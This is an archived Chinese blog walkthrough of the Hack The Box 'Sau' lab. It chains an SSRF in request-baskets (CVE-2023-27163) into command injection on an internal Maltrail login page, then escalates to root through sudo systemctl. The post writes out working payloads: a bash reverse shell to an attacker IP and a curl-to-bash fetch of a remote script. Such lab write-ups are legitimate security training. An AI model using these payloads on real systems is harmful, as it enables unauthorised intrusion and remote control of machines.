---
title: '[记录一次打靶过程]Hack The Box Sau'
author: blog
blog_name: Sw'Blog
blog_url: https://blog.shangwendada.top/
source_url: https://blog.shangwendada.top/index.php/2023/08/10/%E8%AE%B0%E5%BD%95%E4%B8%80%E6%AC%A1%E6%89%93%E9%9D%B6%E8%BF%87%E7%A8%8Bhack-the-box-sau
published_at: '2023-08-10'
archived_at: '2027-01-02'
category: 02-redteam-intranet
tags: []
summary: Hack The Box Sau 启动靶机之后拿到靶机的ip，这里我建议在连接靶场VPN的时候把tcp和udp…
license: 版权归原作者所有
content_hash: sha256:fde629a88e168fd72044cf3f796b9ffd978e43e0aeaa2e129dd13c6fa747617e
---

> **原文标题**：[记录一次打靶过程]Hack The Box Sau
> **作者 / 博客**：blog（[Sw'Blog](https://blog.shangwendada.top/)）
> **原文链接**：<https://blog.shangwendada.top/index.php/2023/08/10/%E8%AE%B0%E5%BD%95%E4%B8%80%E6%AC%A1%E6%89%93%E9%9D%B6%E8%BF%87%E7%A8%8Bhack-the-box-sau>
> **发布日期**：2023-08-10 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Hack The Box Sau

![file](./images/01.webp)

启动靶机之后拿到靶机的ip，这里我建议在连接靶场VPN的时候把tcp和udp的两个协议的配置文件都下载下来，然后分别在kali和windows上面使用，这样就不会导致ip冲突，反复掉线的情况。

## 连接靶机

![file](./images/02.png)

![file](./images/03.webp)

![file](./images/04.webp)

## 漏洞扫描

**nmap扫描端口**

`nmap -p- --min-rate 5000 10.10.11.224`

发现端口如下

![file](./images/05.webp)

**漏洞发现**
其中55555端口比较可疑，我们在web端访问试一下

![file](./images/06.webp)

主要看到Powered by request-baskets | Version: 1.2.1

我们根据这个信息搜索该框架的漏洞

[request-baskets 服务端请求伪造漏洞(CVE-2023-27163)]
<https://avd.aliyun.com/detail?id=AVD-2023-27163>
<https://github.com/entr0pie/CVE-2023-27163>

## 漏洞利用

### 漏洞分析

大概就是:
request baskets服务存在api接口/api/baskets/{name}，/baskets/{name}，这里的name可以任意，这些接口会接收一个forward_url参数，而这个参数存在SSRF漏洞。

向/api/baskets/{name}发送forward_url参数后，需要访问10.10.11.224:55555/{name}来触发SSRF漏洞（请求给定的forward_url）。

利用方法：
之前我们发现靶机的80端口无法直接访问，因此我们可以通过该漏洞访问靶机的80端口，操作方法如下:

![file](./images/07.webp)

首先创建一个url

![file](./images/08.webp)

设置需要利用ssrf漏洞访问的端口，再保存

然后我们就可以直接访问我们刚刚创建的url了
<http://10.10.11.224:55555/swdd>
显示如下:

![file](./images/09.webp)

重点看到这里

Powered by Maltrail (v0.53)
Hide threat
Report false positive

我们可以直接搜索一下Maltrail存在什么漏洞
<https://huntr.dev/bounties/be3c5204-fbd9-448d-b97c-96a8d2941e87/>
发现存在命令执行漏洞

利用方式为:

```
username=;`要执行的命令`
```

命令执行的点位于80端口的login页面中,因此上面的url我们应该更改为
<http://10.10.11.224:55555/swdd/login>

![file](./images/10.webp)

这里我们发现出现了login failed就证明我们成功的进入了登陆界面

### 反弹shell

那么既然我们找到了可以命令执行的地方，那么接下来我们要做的就是直接反弹shell，这里选择使用hackbar

监听12345端口

![file](./images/11.webp)

反弹shell命令,使用post请求

```
  username=;`bash -i >& /dev/tcp/10.10.16.13/12345 0>&1`  #ip,端口自己指定
```

发现这样子反弹shell监听端口无法接受到流量，因此我们换一种方式

![file](./images/12.webp)

创建一个shell.sh的脚本内容如上。

![file](./images/13.webp)

监听80端口的http服务。
命令执行改为

```
username=;`curl 10.10.16.13/shell.sh|bash`
```

![file](./images/14.webp)

流量发送之后查看我们的监听

![file](./images/15.webp)

成功Get Shell

## 提权

方法如下:
<https://gtfobins.github.io/gtfobins/systemctl/>

大概就是我们直接运行
sudo systemctl status trail.service
会出现交互界面,我们输入!sh就能拿到root权限

**注意**
如果直接使用sudo systemctl的话有可能不回出现交互。
我们需要执行

```python
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

进入全交互界面
然后再执行上面的命令

![file](./images/16.webp)

成功提权
